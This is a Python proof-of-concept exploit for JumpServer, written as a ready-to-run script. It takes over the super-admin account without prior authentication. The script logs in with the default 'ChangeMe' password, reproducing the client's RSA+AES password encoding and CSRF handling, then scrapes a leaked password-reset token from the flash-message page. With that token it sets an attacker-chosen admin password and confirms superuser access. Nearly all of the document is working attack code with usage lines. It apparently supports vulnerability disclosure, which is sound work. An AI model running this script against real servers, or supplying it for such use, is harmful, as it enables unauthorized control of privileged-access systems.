#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
JumpServer — Unauthenticated super-admin takeover via password-reset token leaked
in the "password too simple / needs update" flash-message page.

CWE-640 (Weak Password Recovery) + CWE-1392 (Use of Default Credential) + CWE-200.

Dynamically verified end-to-end on official jumpserver/jms_all:v4.10.16:
  login admin/ChangeMe -> flash-message page leaks a valid reset token ->
  reset admin password -> log in as is_superuser=True.  No prior session required.

WHY THIS POC ENCRYPTS THE PASSWORD
JumpServer's web login does NOT accept a plaintext password. The GET /core/auth/login/
response sets a per-session RSA public key in the `jms_public_key` cookie; the client
must submit  <base64(RSA_PKCS1v15(aes_key))>:<base64(AES_ECB(password))>  (see
apps/common/utils/crypto.py `decrypt_password`). This PoC reproduces that exact format,
so it drives the real production login path (not a shell/DB shortcut). It also carries
the Django CSRF token (`jms_csrftoken` cookie) that the login view (@csrf_protect) requires.

PRECONDITION
The target still uses the seeded default admin password `ChangeMe`
(apps/users/migrations/0001_initial.py) — the public vendor default. This applies to any
install where the forced first-login change has not been completed. `ChangeMe` is public
vendor info, so the attacker is a pure network attacker (PR:N).

DEPENDENCY:  pip install requests pycryptodomex

USAGE:
    python3 poc_01_default_cred_reset_token_takeover.py http://<target>
    python3 poc_01_default_cred_reset_token_takeover.py http://<target> --new-pass 'Pwn3d_2026!'
"""
import argparse
import base64
import os
import re
import sys

import requests

try:
    from Cryptodome.Cipher import AES, PKCS1_v1_5
    from Cryptodome.PublicKey import RSA
except ImportError:
    from Crypto.Cipher import AES, PKCS1_v1_5           # fallback package name
    from Crypto.PublicKey import RSA

requests.packages.urllib3.disable_warnings()


def _to16(b):
    while len(b) % 16 != 0:
        b += b"\0"
    return b


def encrypt_password(plaintext, pubkey_b64):
    """Reproduce JumpServer's hybrid RSA+AES login password format:
       base64(RSA_PKCS1v15(aes_key)) : base64(AES_ECB(password))."""
    pub_pem = base64.b64decode(pubkey_b64)
    rsa = RSA.import_key(pub_pem)
    aes_key = base64.b64encode(os.urandom(16))[:16]              # 16-byte printable key
    aes = AES.new(aes_key, AES.MODE_ECB)
    pw_cipher = base64.encodebytes(aes.encrypt(_to16(plaintext.encode()))).decode().replace("\n", "")
    key_cipher = base64.b64encode(PKCS1_v1_5.new(rsa).encrypt(aes_key)).decode()
    return key_cipher + ":" + pw_cipher


def _csrf(s):
    return s.cookies.get("jms_csrftoken") or s.cookies.get("csrftoken")


def do_login(base, username, password):
    """Full production login. Returns (session, response) after the login POST."""
    s = requests.Session(); s.verify = False
    r = s.get(base + "/core/auth/login/", timeout=15)
    pub = s.cookies.get("jms_public_key")
    if not pub:
        raise RuntimeError("no jms_public_key cookie — is this a JumpServer login page?")
    # CSRF token may be in the form and/or the cookie
    m = re.search(r'name=["\']csrfmiddlewaretoken["\']\s+value=["\']([^"\']+)', r.text)
    csrf = (m.group(1) if m else None) or _csrf(s)
    enc = encrypt_password(password, pub)
    data = {"username": username, "password": enc}
    hdr = {"Referer": base + "/core/auth/login/", "Origin": base}
    if csrf:
        data["csrfmiddlewaretoken"] = csrf; hdr["X-CSRFToken"] = csrf
    r2 = s.post(base + "/core/auth/login/", data=data, headers=hdr,
                allow_redirects=False, timeout=15)
    return s, r2


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base_url")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--default-pass", default="ChangeMe")
    ap.add_argument("--new-pass", default="Pwn3d_by_attacker_2026!")
    args = ap.parse_args()
    B = args.base_url.rstrip("/")

    # 1. Log in with the public default credential.
    s, r = do_login(B, args.user, args.default_pass)
    loc = r.headers.get("Location", "")
    print("[*] login %s/%r -> %s %s" % (args.user, args.default_pass, r.status_code, loc[:70]))
    if "flash-message" not in loc:
        print("[-] no flash-message redirect. Admin password may already be changed "
              "(not the default), or an SSO backend is intercepting the login page."); sys.exit(1)

    # 2. Scrape the leaked reset token from the flash-message page.
    fm = s.get(B + loc, timeout=15)
    m = re.search(r"/core/auth/password/reset/\?token=([A-Za-z0-9]+)", fm.text)
    if not m:
        print("[-] no reset token in flash-message page."); sys.exit(1)
    token = m.group(1)
    print("[+] LEAKED admin password-reset token: %s" % token)

    # 3. Use the token to set a new admin password.
    s.get(B + "/core/auth/password/reset/?token=%s" % token, timeout=15)
    c = _csrf(s)
    d = {"token": token, "new_password": args.new_pass, "confirm_password": args.new_pass}
    h = {"Referer": B + "/core/auth/password/reset/?token=%s" % token, "Origin": B}
    if c:
        d["csrfmiddlewaretoken"] = c; h["X-CSRFToken"] = c
    r2 = s.post(B + "/core/auth/password/reset/?token=%s" % token, data=d, headers=h,
                allow_redirects=False, timeout=15)
    print("[*] reset submit -> %s %s" % (r2.status_code, r2.headers.get("Location", "")[:50]))

    # 4. Confirm takeover by logging in with the attacker password.
    s2, r3 = do_login(B, args.user, args.new_pass)
    for _ in range(6):
        loc3 = r3.headers.get("Location", "")
        if r3.status_code in (301, 302) and loc3:
            r3 = s2.get(loc3 if loc3.startswith("http") else B + loc3, allow_redirects=False, timeout=15)
        else:
            break
    prof = s2.get(B + "/api/v1/users/profile/", timeout=15)
    if prof.status_code == 200 and prof.json().get("is_superuser"):
        print("[+] TAKEOVER CONFIRMED: logged in as %s is_superuser=True with attacker "
              "password %r" % (prof.json().get("username"), args.new_pass))
    else:
        print("[-] takeover not confirmed (profile HTTP %s)." % prof.status_code)


if __name__ == "__main__":
    main()
